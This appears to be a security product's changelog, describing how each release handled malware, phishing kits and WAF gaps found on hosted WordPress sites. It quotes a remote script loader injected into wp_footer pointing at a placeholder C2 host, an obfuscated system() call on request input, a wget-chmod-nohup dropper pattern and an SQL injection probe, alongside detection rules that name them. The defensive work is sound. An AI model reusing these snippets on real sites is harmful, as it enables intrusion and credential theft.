  owner measured 55-57 seconds of "Checking…" after the tick on the site
  page (also from a home address): the portal answers only after the
  website's server reloads LiteSpeed for the pass list. Customers ask to
  turn such a CAPTCHA off; the owner wants Cloudflare-like speed. Now, in
  site mode with the page in use, the portal asks the agent for
  `captcha.sitepass` (ip, host, also, minutes): it returns a pass-cookie
  value from the shared rotating slots (`SitePasses.GiveAll`, recorded for
  the website's address and the solving address); the portal hands it to
  its framed page, which posts it to the site page (its origin only); the
  site page checks it (`xg_gate`, 32 hex, max-age at most 2 days) and
  sets it on the website (path /, SameSite=Lax, Secure on https) and goes
  back. The WAF accepts the cookie when `Central.SitePage` has Slots (the
  same two rules as the old port mode, LiteSpeed-safe), and a value sent
  from another address is withdrawn as before. No reload per pass. An
  older agent ("unknown action") or a page no longer in use falls back to
  `captcha.pass`; a refusal (banned) stays a refusal. The portal's
  countdown setting (default 5 s) still applies; 0 sends the visitor back
  at once. Tests: captcha `TestSitePageSetsPassCookie`,
  `TestGiveAllAddresses`, `TestSitePageFixture`; waf
  `TestSitePageRedirect`, `TestSitePageOnApache` (valid cookie 200, wrong
  cookie 302); core `TestSiteModeWithoutPortFallsBack`; portal
  captcha.test.ts and a Chromium test (site page, tick, cookie on the
  website, back in under 8 s). `test/agent-update.test.ts` times out here
  on the base too (no network).
- **Release 0.24.37: the portal's answer is not cut off on the server
  hosting it** (2026-11-06). Retest of 0.24.36 from the IPDB-listed VPN:
  the page opened, the check was recorded `passed, via site-page` on the
  portal, but the browser showed "Network error": the portal answers only
  after the website's server reloads its web server for the pass (10-30
  s, up to 90), and the agent's CAPTCHA server cut the proxied request
  at its own 20 s limits. Requests passed to the portal now get 2 minutes
  (per-request deadlines, ResponseHeaderTimeout). Test
  `TestPortalSlowAnswerOutlivesServerLimits` (fails without the fix).
  Open idea for the owner: make a site-page pass instant like the old
  port mode (a ticket traded for the shared pass cookie instead of the
  pass list, which needs that reload).
- **Release 0.24.36: the portal's CAPTCHA domain is never caught by the
  firewall of the server hosting it** (2026-11-06). The owner tested the
  new site page from a VPN (37.203.35.18, IPDB-listed): business400's
  `https://kendricklamar-store.com/xpguard-verify/` opened, but the
  framed `xpguardcaptcha.site/v` said "redirected you too many times".
  xpguardcaptcha.site (and app.xpguard.org) are hosted on business900;
  its firewall sends every web connection of an IPDB-listed or banned
  address to the agent's CAPTCHA server, which sent the visitor to the
  portal's page, i.e. back to itself, endlessly. Any blocked visitor of
  any business900 website looped the same way. Now the agent's CAPTCHA
  server sends a request whose Host is the CentralURL host straight on to
  the web server (any method, path and query; `X-Forwarded-For` set to the
  address it saw, a visitor's own header dropped; the portal trusts the
  fleet's servers as proxies, `server/src/proxy.ts`). Only for connections
  the firewall redirected from ports 80/443. Test
  `TestPortalDomainOnThisServerPassesThrough`. Note: run the agent tests
  with `go test -p 1 ./...` here; core and firewall share the kernel's
  tables and fail at random when run in parallel.
- **Release 0.24.35: site-mode CAPTCHA on the website's own address,
  no port** (2026-11-06). The owner asked that site mode stop using port
  7743 and run on the website's own domain. New: every website serves
  `https://<website>/xpguard-verify/` (port 443, the website's own
  certificate) by one global Apache alias (`xpguard-verify.conf` in
  `/etc/apache2/conf.d` on cPanel, `/etc/httpd/conf.d` on RHEL,
  `conf-enabled` on Debian; LiteSpeed reads the same includes) to
  `/usr/local/share/xpguard/verify/index.html`, a static page like the
  hostname page that frames the portal's check with `fs=1`. The portal
  lets that website frame it once its server confirms the website is its
  own (`siteConfirmed`, as before), the pass goes through the pass list
  (`via: site-page`) and the page sends the visitor back. The WAF sends
  suspects to `https://%{Host}/xpguard-verify/?...` and does not inspect
  that path (rule 7700073, after URL decoding and `..` normalising; the
  folder serves no scripts). The alias is written by the WAF apply when
  site mode is on (switched to a comment, not removed, after); the page
  is used only once the 10-minute self-test fetches it on the server's
  hostname; until then, or where the web server does not honour the
  alias, the old port mode stays automatically. Hostname and portal modes
  unchanged. A website without a valid certificate shows the browser's
  warning on that page, as it would on its own pages. Tests: captcha
  `TestSitePage`, `TestCheckSitePage`; waf `TestSitePageRedirect`,
  `TestSiteAliasPath`, `TestSitePageOnApache` (alias on any Host, scripts
  403, `../` past the page still gated); core
  `TestSiteModeWithoutPortFallsBack`; portal captcha test (frame-ancestors
  for the confirmed website only, verify via site-page).
- **Release 0.24.34: remote-eval loaders, open file manager, Alfa CGI/SSI**
  (2026-11-06). bitepestcontrol.com (superfast, bitepest): the owner's
  assistant found a stolen WordPress admin (`admin1`, March 2026) that
  installed wp-file-manager and dropped admin.php (curl from GitHub,
  `eval('?>'.$output)`), sd.php (JPEG bytes then `<?=` fetching a text
  file and `eval("?>" . $content)`), 1.php (an unauthenticated file
  manager, "Plugin Name: PNG Optimizer Pro", in the site root) and the
  Alfa shell's 1337_DATA/alfacgiapi/perl.alfa (Perl CGI running base64
  `cmd`) and alfa_shtml/alfa_ssi.shtml (SSI running a command from the
  cookie) with its SSI-enabling .htaccess. Evidence zip kept out of the
  repository. None of these had a finding; `.shtml` and `.alfa` were not
  even in `ScriptExts`. The 226 `HTML.SEOSpam.HiddenGambling` findings of
  the account are right: whole gambling doorways (AGUSTOTO) written as
  `<page>/index.html` over the site's URLs. The assistant's "WAF off on
  this vhost" is wrong again (211 blocks there in 7 days; the Off blocks
  are cPanel's proxy subdomain vhosts); the attacker used an admin login.
  New: `PHP.Backdoor.RemoteCodeEval` (a remote fetch and `eval('?>'.$x)`
  or eval of a `curl_exec` result), `PHP.Webshell.FileManager` also for
  managers with no login check (`move_uploaded_file`, 5+ file
  operations, 4+ request parameters like path/delete/chmod/unzip, no
  `reAuth`, no class), `Webshell.Alfa.Component` (files in alfacgiapi,
  alfa_shtml, ALFA_DATA folders), `SSI.Webshell.Exec` (exec/include of
  a variable set from the cookie or query), `Perl.Webshell.CGI` (a Perl
  CGI running request input); `.shtml`, `.shtm`, `.stm`, `.alfa` are
  read now. Test `TestFleetRemoteEvalAndAlfaParts` (a local template
  eval, a JSON update check, a login-protected manager, ordinary SSI and
  a Perl mailer stay clean). Owner to check: WHM » Additional MySQL
  Access Hosts on superfast (the report names
  r9---ln-uvu-joml.googlevbdeo.com and mnc851.mcc405.cub.9gccnetwork.org
  for every database user).
- **Release 0.24.33: operator-panel bank kit, droppers, split decoder**
  (2026-11-06). mangomela.com.au was listed by Google Safe Browsing
  (Search Console: /wp-merc/). The owner's zip (kept out of the
  repository): a Mercantil bank kit in a fake `wp-merc` folder (login
  copy, `loade830.html` polling the operator's panel `acciones.php?
  accion=verificar` and sending the victim to sms/cvv/preguntas pages,
  `cvv.html` posting `?accion=cvv`, `data/*.json` victim records, an
  operator `login.php`), eight 270-byte droppers (`firewall-<hex>.php`,
  `dosya.php`, `web-dropper.php`: wget -O hidden file && chmod 700 &&
  nohup) and `apalah.php` (3.2 MB: a payload in 200,000 `$z .= "...";`
  pieces, `$fn = 'base'.'64_decode'`, decoded twice, eval). No file had a
  finding. New: `PHP.Dropper.DownloadAndRun` (exec family with wget/curl,
  chmod +x/700 and nohup or a run), `PHP.Obfuscated.HiddenDecoder` (eval
  with a decoder's name spelled in pieces or escapes; `disguisedNames`
  shared with hiddenname.go), `Phishing.Kit.OperatorLoader` (a page that
  polls with fetch/XHR and sends the visitor to 2+ step pages named sms,
  otp, cvv, token, pin, preguntas, card…), `Phishing.Kit.CardStep`
  (fetch/ajax with `accion|action|step|paso=cvv|cvc` or
  `accion=tarjeta`), and Latin American banks in the clone-page brands.
  sms.html, preguntas and the operator login stay without a rule (too
  close to real 2FA pages); the kit stops working without its loader,
  card page and login copy. Test `TestFleetOperatorPanelKit` (inert
  fixtures; a download without a run, a plain decoder name, an order
  status page, a saved card stay clean).
- **Release 0.24.32: login copies that send to Telegram from the browser**
  (2026-11-06). Spaceship suspended recaptcha.world (the old CAPTCHA
  domain) for phishing: its report was a CAPTCHA link
  (`v?s=<business200 websoul>&h=glasgowfitness.com&u=/wp-content/
  maintenance/assets/HOT2.htm`), i.e. our CAPTCHA in front of a hacked
  customer site, which then sent the visitor on to the phishing page.
  HOT2.htm: a Microsoft sign-in copy (title "Sign in to your Microsoft
  account"), address and two passwords posted from the browser to a
  Telegram bot with the visitor's IP; it sat in WP Toolkit's maintenance
  folder (template.phtml, timer.js, Plesk logo: legitimate, keep). No
  finding: `Phishing.CloneLoginPage` needed a known brand title and a
  form posting to .php. New `Phishing.Credentials.TelegramExfil` (virus):
  html/htm/php/phtml with `api.telegram.org/bot`, a password field (HTML
  or script) and a browser-side send (fetch, XMLHttpRequest, jQuery,
  sendBeacon, a form to the bot). The brand list also knows "Microsoft
  account". Test `TestFleetClientSideTelegramPhish` (inert fixture; WP
  Toolkit's page, an order form to Telegram, a site's own login stay
  clean). The owner's reply to Spaceship explains the CAPTCHA link; the
  new CAPTCHA domain xpguardcaptcha.site is already visited by the same
  abuse scanner range (85.237.212.x): hacked sites behind it must be
  cleaned fast.
- **Release 0.24.31: self-healing kits on s1 (cron, ~/logs, hex worm)**
  (2026-11-06). The owner's server assistant found load 20 on s1 and sent
  an evidence zip (password `infected`; kept out of the repository).
  Verified: 8 accounts ran malware from cron every minute. Family A, an
  SEO kit (C2 joingroup-id.com): droppers `~/logs/cache_gc.php` and
  `cache_gc-N.php` (vertixsol 13, azfar 4, imperialtradelin,
  kutradingcom) rewriting doorway pages (index.php, indexer.txt,
  .sitemap.php, .sitemap_indo.php); each page was quarantined and
  removed again 4,200+ times (`repeats`), the droppers had **no finding**:
  every scan skipped `~/logs` (`skipInHome`), though `plantedByName`
  knew PHP there is planted. Family B, a worm: one-line PHP class with a
  string decoder, named `.<40 hex>` in the home folder, `~/.cache` and
  CageFS tmp, rewriting its crontab (kiccom, anarkali, lcciweb,
  rahimand); the home copy had no finding, the ~/.cache copy only
  `CodeInNonScript` (suspicious). The cron monitor saw the worm's crons
  on 2026-10-18 but only alerted (the hidden-folder rule is weak), and
  `runsMalware` only knew files with a virus finding, so `cron.disable`
  never switched them off. The crontabs also hold `#suspicious-cpg`
  lines: cPGuard was installed on s1 at some time (open question of the
  security review answered).
  - **Fixed:** (1) cron rules, malicious: an interpreter running a script
    in `~/logs/`, or a hidden file named by 32-64 hex; (2) the cron
    monitor asks the scanner about the file a job runs (`JudgeFile` ->
    `Scanner.Malicious`) when it has no finding; (3) a returning
    quarantined file (3rd return) runs the cron check at once
    (`onReinfection`, at most once a minute), so the job is switched off
    within a minute instead of the loop running on; (4) scans read the
    scripts (and hex-named files) in `~/logs`, not the logs;
    (5) `PHP.Planted.HiddenRandomName` (virus) for PHP in a hidden
    hex-named file without extension in an account. All 15 droppers and
    16 worm copies of the evidence are virus now. Tests:
    `TestFleetSelfHealingKitHomes`, `TestCronSelfHealingKits`.
  - **Owner's suggestion (delete instead of quarantining again):** already
    so since 0.23.x: a file back with the same content as its quarantined
    copy is removed and only `repeats` grows (`Record`), no new copy, no
    disk use. What was missing was stopping the source (above).
  - **Not changed:** abouts.php (an HTML page), img.txt (image links) and
    the kit's .htaccess (sitemap rewrites) are the doorway's data; its
    PHP (index.php, PHP.SEO.Cloaking) is caught. Report items repeated
    from the 2026-11-05 audits (realtime "misses" with root's files, path
    scans, PHPLock .htaccess, AI, feeds, max size, PL1, PK) as answered in
    0.24.29. The load figures (agent 250% -> 3%) come from the report;
    the agent log sample (4,000 lines) shows the loop, not CPU.
  - Owner to do on s1: clean the 8 accounts (the assistant set the files
    to chmod 000 + chattr +i; `chattr -i` before the scanner can act),
    passwords, plugins; block joingroup-id.com; itnoaa (axnpro.com) spam
    site; PHP max_execution_time 1500 on s1.
- **Release 0.24.30: root's files stay unscanned** (2026-11-05). Owner's
  decision: `xpguard-agent check` skips files owned by root again, like
  the running agent (0.24.29 had made the manual check read them).
  Everything else of 0.24.29 stays.
- **Release 0.24.29: four server audits (DeepSeek MCP) checked**
  (2026-11-05). The owner's WHM assistant audited business200.websoul,
  superfast (its report said Apache and 0.21.24: it is LiteSpeed),
  business500 and s1. Every claim checked against the code and the live
  logs. **Fixed:**
  - **WAF bypass through the self-test probes (real, found while
    checking a claim).** The probe rules (`IDMechProbe` 7700080+,
    `IDScoreProbe` 7700850+, `IDMultipartProbe`) relaxed the WAF (allow, DetectionOnly, threshold up to
    10000, 949110 removed) for any request to
    `/xpguard-crs-selftest/mech|score|mp/...`, from anyone; WordPress and
    other front controllers answer that path, so an attack sent there
    reached the site with no rule. Each probe now chains to
    `REQUEST_HEADERS:X-XPGuard-Probe` = the agent's key
    (`<rules dir>/selftest.key`, 0600, made once); disruptive actions on
    the first link, setvar/ctl on the last. Tests:
    `TestSelfTestProbesNeedTheKey`; `TestCRSSelfTestEveryLevel` (Apache +
    CRS 4.18: every way still passes with the key; allow, DetectionOnly
    and score_100 with an attack and no key are 403).
  - **Ban evasion**: `isSelfTest` treated any event whose URI merely
    contained `/xpguard-waf-selftest` or `/xpguard-crs-selftest` (also in
    the query string) as the self-test: never counted, never banned. Now
    only a self-test path asked from a loopback address. Test
    `TestSelfTestEventsOnlyFromThisServer`.
  - **Self-test after every Apply**: business500 ran it 1,059 times a day
    (every 20-80 s, 15,866 log rows a day) though most applies loaded
    nothing. A passed result is used again until the web server loads new
    rules (`markLoaded`) or an hour passes; a failure is retested at once.
    Test `TestSelfTestOnlyAfterALoad`.
  - **Scanner, hidden runner name**: `$f="\x73\x79\x73\x74\x65\x6d";
    $f($_GET['c'])` and `$a='sys'.'tem'; $a(...)` were not caught (the
    plain one-liners, EICAR and base64 eval were). New
    `PHP.Backdoor.HiddenFunctionName` (hiddenname.go): a variable whose
    literal value, spelled in pieces or escapes, is system/exec/
    shell_exec/passthru/popen/proc_open/pcntl_exec/assert/create_function
    and is called with request data. `TestFleetHiddenFunctionNameShell`
    (inert fixtures; plain names, harmless functions in pieces, names
    never called with the request stay clean).
  - **BoldGrid Backup locator** (business500 liberato, 5,073 quarantines
    of `wp-content/.boldgrid-backup-locator.php`, recreated by the
    plugin): code that only refuses a direct request and returns a fixed
    text is inert (`guardThenReturn`); with request data, another call,
    an include or a variable call it stays a finding.
    `TestFleetBoldGridLocator`.
  - **Daily scan after a restart**: a daily scan cut short by the agent's
    restart left that day's changes to no scheduled scan. Daily/weekly
    now start at the last finished whole-server scan when that is older
    (up to 7 days, `sweepSince`). `TestDailyScanCoversAnInterruptedDay`.
  - **Wrong claims (left as is):** "CRS off on customer vhosts / SQLi 200
    on real domains": the tests came from the server's own address,
    which `exempt-ips.txt` never inspects; the same SQLi/XSS from
    127.0.0.1 on digitalvortax.site was refused (942100, 941100) and
    attackers are refused on the named domains (aafmanpower.ae 942151);
    the `SecRuleEngine Off` blocks in httpd.conf are cPanel's proxy
    subdomain vhosts (cpanel./webmail.), one per domain. TRACE/PUT 200:
    same own-address test (911100 refused it from 127.0.0.1). Trusted
    list "AWS ranges": only services' official addresses (100.24.x,
    98.84.x are not in it). Agent socket 0666: SO_PEERCRED decides (root
    admin, users their own account). CAPTCHA ports public: the pass is
    sent there directly. Htaccess.Hacked.PHPLock "false positive": the
    files deny py/exe/php/suspected and allow only index.php in plugin and
    wp-includes folders: the malware lock, real (s1 greenbi1,
    tvtodaynews; the signature was paused for mass quarantine). macOS
    `__MACOSX/._*.php`: excluded since 0.23.x (old rows). EICAR: detected
    (`EICAR-Test-Signature`); the realtime/manual "misses" were files made
    as root. Feeds "stale": written only when the portal's LMD feed
    changes. trim_max_percent is file trimming, not the database. Log
    rotation, AI fallback, max_file_size (PHP read at both ends) as
    before.
  - **Valid, owner to decide:** CRS threshold 10 at level normal (a
    single critical rule, e.g. `?id=1' OR '1'='1` or an onerror XSS in a
    POST, passes; level strict = 5 with soft block); PK in
    ignored_countries also skips brute-force and DoS bans for PK
    addresses and doubles their CRS threshold; fleet servers' addresses
    exempt from each other's WAF; auto_suspend off, no notification
    e-mail, no Safe Browsing key; ClamAV on but no ClamAV databases on
    business500 (our engine scans; install freshclam or switch it off);
    WAF events 35 days (business500 ~245k rows/day, 2.7 GB database).
    Account clean-ups: btkrate (business500) mu-plugins
    wpmaintenance-cache.php comes back (1,472 times: a dropper elsewhere,
    cron or database), PHPLock .htaccess on s1 accounts.
  - Known: `TestCRSSelfTestEveryLevel` "normal: probe without a way: HTTP
    404" fails before and after this change (the weak probe passes at
    threshold 10). After the update check business600 `waf.status`
    `self_test.ways` (all "passes" expected with the key).
- **Release 0.24.28: theme stylesheets built by PHP; search engine review**
  (2026-11-04). Review after 0.24.27 of every WAF, firewall and CAPTCHA
  event of Google (66.249.64.0/19) and Bing (40.77.167, 157.55.39,
  207.46.13) addresses in 24 hours on all 17 servers. The firewall and
  the CAPTCHA stopped none of them; no fake-bot rule (7700506/7700507) and
  no shop filter rule (7700509/7700510) refused a real one. What the WAF
  refused them were URLs that are not pages: add-to-cart, wishlist and
  compare links (7700508, kept on purpose: never indexed, and a 403 only
  drops that URL), wp-includes PHP files (7700309), error_log (7700201),
  "/wp-*.php" (7700311), php.ini, repeated folders, uploads listing, and
  `?author=N` (7700303: WordPress only redirects it to /author/<name>/,
  which stays open, so it is kept). Most of server100's 9,600 were
  ayantraders.pk spam URLs (`/?items/<digits>_sthml&add-to-cart=`) left
  in Google from an old hack. **One real fault, fixed:** a shop script's
  theme stylesheet `assets/front/css/styles.php?color=191919&header_color=
  ffffff…` (sanitarydepot.pk, sanjhihatti.com on s5) was refused by
  7700321 for every visitor and for Google's renderer (~30,000 in 7 days),
  so the pages showed without their theme. IDThemeColorCSS only knew
  css/color*.php. New: IDThemeColorCSS+1000/+2000 allow a GET of a
  css-folder PHP named style/colour/theme/skin/custom/dynamic when a
  parameter is named after a colour and every value is a colour (or a
  version like 2.4.1); one other value (a command) and the file stays
  refused. The page's HTML-escaped link (`&amp;`) works too. Tests:
  `TestPackagesOnApache` (real Apache + ModSecurity: three stylesheets
  pass, four shell requests in css folders stay 403),
  `TestExclusionsWithoutRuleRemovalAtRunTime` (the marker for LiteSpeed).
- **Release 0.24.27: the release key is in the agent** (2026-11-04). The
  owner made the key and saved the private half as the GitHub secret
  `XPGUARD_SIGNING_KEY`; its public half is now `ReleaseKey`
  (MCowBQYDK2VwAyEApXbDMebscfweJdqWISr97R790PM9Lz4dP4oGAWMXUoY=). 0.24.27
  is the last update the fleet takes by checksum only (agents up to
  0.24.26 have no key); from 0.24.27 on every agent update must carry the
  Release workflow's signature. The portal image now waits for the GitHub
  release v<VERSION> (up to 15 minutes after a push) and never builds an
  unsigned agent. If the Release workflow fails ("not the public half"),
  the secret is not this key's private half. Test: `TestBuiltInReleaseKey`.
- **Release 0.24.26: release signing, fake Adobe download kit** (2026-11-04).
  - **Release signing (owner's choice: key in GitHub).** Agents with a
    release key built in (`agent/internal/updater/signature.go`,
    `ReleaseKey`, an Ed25519 public key in PEM) take an update only with
    a valid `<binary>.sig` (base64 of the Ed25519 signature of the
    binary) from the portal, whatever its checksum says: a portal taken
    over cannot run its own agent on the fleet. The private key is the
    GitHub Actions secret `XPGUARD_SIGNING_KEY`; `.github/workflows/
    release.yml` builds the agents on every VERSION change on main, signs
    them (openssl pkeyutl -rawin), checks the key in the source is the
    secret's public half, and publishes the GitHub release v<VERSION>
    (binaries, .sha256, .sig). The portal's image takes its agents from
    that release (`scripts/fetch-agent.sh`, sha256 checked); while the
    agent has no key it builds them itself when there is no release, as
    before; with a key it waits up to 15 minutes for the release and
    otherwise fails the build (never an unsigned agent). `/downloads/`
    serves `.sig`; `xpguard-agent release-key` prints the built-in key.
    0.24.26 has **no key yet**: the owner creates it (commands below),
    saves the private key as the secret and sends the public key; the
    next release puts it in `ReleaseKey`, and from that release on every
    update must be signed. Key commands (on the owner's PC; Git Bash on
    Windows): `openssl genpkey -algorithm ed25519 -out xpguard-release.pem`
    and `openssl pkey -in xpguard-release.pem -pubout`. A lost private key:
    agents keep running but take no update until reinstalled with a new
    key (keep a backup). The first install (install.sh) still trusts the
    portal it is run from (the owner runs it). Test:
    `TestUpdateNeedsReleaseSignature`.
  - **Fake Adobe download kit** (server100, aloradecor.com, Hetzner abuse
    from Outseer as a RAT; uploaded into WordPress as `a/adobelanding/`
    and none of it had a finding): a checkbox "I'm not a robot" that only
    sets a session flag (`Phishing.FakeCaptcha.CheckboxGate`), a visitor
    logger to a Telegram bot (`Phishing.Collector.TelegramVisitLogger`:
    the visitor's address and a geo lookup sent to api.telegram.org, then
    a redirect, no form fields), a page saying the document "requires the
    latest version of Adobe Acrobat" that downloads by itself from another
    site (`Phishing.FakeUpdate.DownloadLure`), and download.php, a
    one-line 301 to a ScreenConnect access client
    (`Malware.Redirect.RemoteAccessInstaller`: a redirect, not a link, to
    a remote-access installer from a small file or for an unattended
    `e=Access` session; IT companies linking their support client stay
    clean). The earlier ClickFix rule needs a clipboard command and
    Win+R/Ctrl+V steps; this kit has none, which is why it passed. All
    four script files of the real kit are caught (local check). Fixture:
    `TestFleetFakeAdobeDownloadKit`. The account aloradecor was a target
    of ecommupscale's symlink farm (wp-config.php, .env, .accesshash,
    2026-10-22): its credentials should be changed.
- **Release 0.24.25: quarantined zips rechecked** (2026-11-03).
  - After 0.24.24 `findings.recheck` cleared joomlash's restore.php (both
    copies, the full 330 KB file), kickstart.txt and AjaxserverModel.php;
    restored with `findings.recheck_apply` ids 1852, 1840, 1844, 2897 on
    the owner's word. The quarantined extension zips (Archive.*:
    com_akeebabackup-pro.zip, JExtStore zips, diginix-opslag_3.0.0.zip)
    were "skipped": recheck only judged scripts. A quarantined .zip with
    an Archive.* signature is now judged by its members (scanZip, as the
    scan does). Fixture: TestFleetRecheckQuarantinedZip (fails on 0.24.24).
    Next: recheck ids 3772, 1851, 1845, 1842, 1841, 1838, 1837 on
    business600 and restore the clean ones.
  - Fleet check of real search crawlers (7 days, connector): Google
    addresses (66.249.x) had ~45,000 403s: 7700508 (crawler on
    add-to-cart/wishlist/compare links, ~38,000, mostly ayantraders.pk on
    server1.superfast), 7700510/7700509 (shop filters, fixed in 0.24.24),
    7700309 (wp-includes PHP files), 7700201 (error_log), CRS only on
    /php.ini, 7701511 (remove_item links). 7700507 (fake Googlebot) never
    hit a real Google address; no CAPTCHA; fw.check shows Google and Bing
    as TRUSTED-SERVICE. Bing (40.77.167.x, 157.55.39.x, 207.46.13.x,
    52.167.144.x): junk and spam-link URLs (repeated folders, %0A,
    setup-config.php, php.ini), 7700303 ?author=1, 7700508 compare links.
    7700508 stays for search engines on purpose (each add-to-cart writes
    a session and runs the shop uncached; these URLs are never indexed).
- **Release 0.24.24: Google's other crawlers on shop filters, Akeeba
  Kickstart** (2026-11-03). Four support tickets checked with the
  connector.
  - WAF: batquitraders.com (business200, batquitr) had Google's crawlers
    from Google's own addresses (66.249.79.6/.7) refused by 7700510 on
    brand filter URLs: Storebot-Google and GoogleOther do not say
    "Googlebot", and 7700509/7700510 exempted search engines by
    User-Agent only. New marker 7703510: a trusted address (tx.xg_trusted)
    whose User-Agent names a search engine (google, bingbot, applebot,
    yandex, duckduck, baiduspider …) sets tx.xg_search, and 7700509,
    7700510 and 7701510 skip it (guardChains, so LiteSpeed too). The same
    User-Agent from elsewhere and AI crawlers from their own networks
    (GPTBot) are still refused on filters. Tests:
    TestShopFilterRulesLetVerifiedSearchEnginesThrough, Apache
    TestRealAndFakeCrawlersOnApache (new cases fail on 0.24.23).
  - Scanner: Akeeba Kickstart's restore.php (Akeeba Backup Pro package,
    330 KB, 2025 build) and Akeeba Solo's kickstart.txt (joomlash,
    business600) were PHP.Backdoor.FileDropper / Disguised.PHPFile: the
    only request read, getQueryParam() ($_REQUEST), sits right above
    debugMsg(), which appends to a fixed debug.txt, so the 200-byte
    "request near a write" test matched across two functions. The
    dropper test now needs both in the same function (`nearInFunc`: no
    named function starts between them). Droppers at the top level or in
    one function are still caught. Fixture: TestFleetAkeebaRestoreDebugLog
    (fails on 0.24.23). The first 40 KB of the quarantined copy were read
    (vendor code); the quarantined copies still need a recheck after the
    update (findings.recheck) before anything is restored.
  - Checked, no engine change (the blocks were right): metorbix.com and
    batquitraders.com 7700506/7700507 hits all come from 104.28.x
    (Cloudflare WARP, the customer's own tools) with "Mozilla/5.0" alone
    or a Googlebot User-Agent; real Googlebot never comes from there.
    46.4.220.84 (Hetzner) walking per_row/shop_view combinations is
    7700509 doing its job. transformplasticsurgeryclinic.com (business500):
    7700503/7700507 refused GPTBot/ClaudeBot/Googlebot User-Agents from
    Google Cloud (35.x, 34.x: SEO audit tools that fake crawler names);
    35.201.234.8 also probed /proc/self/environ and
    x-middleware-subrequest (Next.js CVE), so its CAPTCHA was right. Real
    crawlers from their published networks are trusted and never get the
    CAPTCHA. batquitraders.com port 80 "500, Server: Pingora": no xPGuard
    code answers with 500 or names Pingora; HTTPS works on the server, so
    the 500 comes from a proxy in front of the site (its DNS), not from
    the server.
- **Release 0.24.23: the fake Cloudflare check loader** (2026-11-02).
  expresswrap.ae (server1.superfast, user expressw) showed a fake
  "Verify you are human / Performance & security by Cloudflare" page a
  few seconds after load; the site is not on Cloudflare. Cause (found by the
  owner's server assistant, evidence zip): one line appended to the active
  theme's functions.php, `add_action('wp_footer', function () { echo
  '<script>var s=document.createElement("script");s.src="https://<c2>/kbS0.js";
  ...</script>'; }, 99);`, on six installs of four accounts (expressw
  astra, signfact ohio, integrat drmariaphysio renew-medical and igrowseo
  seoz, hajraqur mission-child, filampro mokko-child), waves 2026-10-09,
  10-15, 10-28 (c2 karmazarbaza.com, franfrbar.com, frclau.com). The page
  is built in the browser, so no text of it is on the server; xPGuard had
  no rule for the loader. New: PHP.Injector.FooterScriptLoader (a
  wp_footer/wp_head/login hook printing only a script that loads a
  mixed-case randomly named .js from another domain's root; Crisp, Tag
  Manager, named widgets and wp_enqueue_script stay clean), and the file
  is put back without the loader's lines (trim, up to 90% because the
  engine knows the lines; php -l and a rescan must pass) instead of the
  theme's functions.php being taken away. All nine infected copies from the
  evidence are caught. Fixtures: TestFleetFooterScriptLoader(Trimmed).
  Open: LiteSpeed's server-level cache keeps serving the old page after a
  clean-up until it is purged; the minahsp1 symlink farm had targeted
  expressw's wp-config.php, .env and .accesshash (credentials to rotate).
- **Release 0.24.22: false positives from the 10 servers still scanning**
  (2026-11-01). The owner asked for samples of the running scans (8,715
  findings collected read-only, nothing restored there: the owner restores
  after the scans finish) and a release. Fixes, fixtures in
  TestFleetFullScanOwnPages, each failing on 0.24.21:
  - `.log` is a log, never a renamed script: cPanel's
    `~/logs/<domain>.php.error.log` had been read as PHP and quarantined
    as PHP.Planted.InLogsFolder (business500 ~307, business600 ~382, all
    live error logs; restore them once the scans finish).
  - Uploader: a destination from tempnam(sys_get_temp_dir(), ...) is no
    sent name (PHPMailer examples, 272 on six servers).
  - Package tests (`tests`/`Tests`): EncodedPayload, HaltCompilerPayload
    and GotoFlow there are samples (PHP_CodeSniffer .inc, Symfony router
    fixtures); hidden files there too unless random-named or mode 000.
  - DynamicCall: `$_SERVER[..] (` inside a single-quoted string is text
    (Yii requirements messages, 28 on business800).
  - inertPHP: exit(0) (Sucuri audit queue), and a guard then only text
    (CodeIgniter application/logs/log-*.php).
  - EncodedPayload: base64 JSON settings with no code (CURCY).
  - /var/imunify360 is never scanned or acted on (23 cleanup_storage
    copies on business600).
  Seen in the samples, for the owner: the `.<32hex>system/` and lscache
  worksec.php campaign on business800 glammyco (many still "detected"),
  business500 loomloop, s5 lawyerspoint, superfast minahsp1; malware in
  cPanel folders (.cphorde, .subaccounts, ssl/, tmp/webalizer,
  tmp/awstats) on s1 dialaca1, business800 tacinfoc and javeriaj,
  superfast oservice; PHPLock floods at faranhos (business500), kskardu
  (s5), glammyco (business800); vps900 scan 44 has no findings (stuck).
  Not fixed yet (probable, unread): wpbingo lookbook DynamicCall,
  PrestaShop AdminModules/AdminImport RawUploadName, Seraphinite and
  cache plugins' Cloaking, goodlayers-core, getID3 demo, LightnCandy,
  laravel-sign-in-with-apple, SuiteCRM IncludeNonPHP, js-beautify
  unpacker, GoDaddy ManageWP worker (needs a manifest check, not a rule).
- **Release 0.24.21: scanner false positives of the full scans**
  (2026-11-01). The owner asked for the release after the review of the
  7 finished servers (not waiting for the other 10). Fixes, each with an
  inert fixture in fleetfp_test.go TestFleetFullScanOwnPages that fails
  on 0.24.20: Webshell.Uploader (extension list, login in an included
  file, a database record), Spam.Mailer (contact form with a copy to the
  visitor), Planted.HiddenFile (updater `.temp.<ns>.` copies beside the
  file), SplitFunctionName (Codestar helpers), IncludeNonPHP (stops at the
  PHP block's end), WPAdminLogin (command-line-only tools), inertPHP (an
  empty "<?php"), evalOrAssert (assert of instanceof/type checks runs
  nothing: PayPal Payments' PackedOneLiner), CommandInjection (awk's $1
  in a fixed command; request data only inside escapeshellarg), and
  EncodedPayload in a package's tests folder (test vectors). Still open:
  see "Plan for the next fixes" below (vendor file writers, rule words in
  security plugins, new $class factories, seraphinite, penci, HTTrack
  stub, seoaal, Installatron, other products' quarantine, scan stalls).
- **Release 0.24.20: LiteSpeed comment exclusion** (2026-10-31).
  0.24.19's probes on business600: `remove_target_ids` and
  `remove_target_range` refused, so LiteSpeed takes no field out of a
  rule in any way (tag or id). Multipart: args, files, files_names seen,
  request_body not seen, the same as Apache; MULTIPART_PART_HEADERS does
  not exist there, so 922100/922120/922130 cannot be replaced by a rule
  and stay a gap (uploads are still scanned by 7700101).
  The four field exclusions on LiteSpeed:
  - 7700014 (WooCommerce Store API): removes by tag, which works there.
  - 7700017 (static-file cookies): LiteSpeed sends static files without
    ModSecurity (its documentation), nothing to do.
  - 7700019 (comment fields): rendered for LiteSpeed
    (`Dynamic.LiteSpeed`, from the detected target) it also sets
    `tx.xg_no_sqli=1`: the comment post skips the SQL injection family
    whole (WordPress stores comments with prepared statements and casts
    its ID fields); XSS and the rest still check it. SQL injection in
    comment_post_ID is let through there (WordPress casts it to a number).
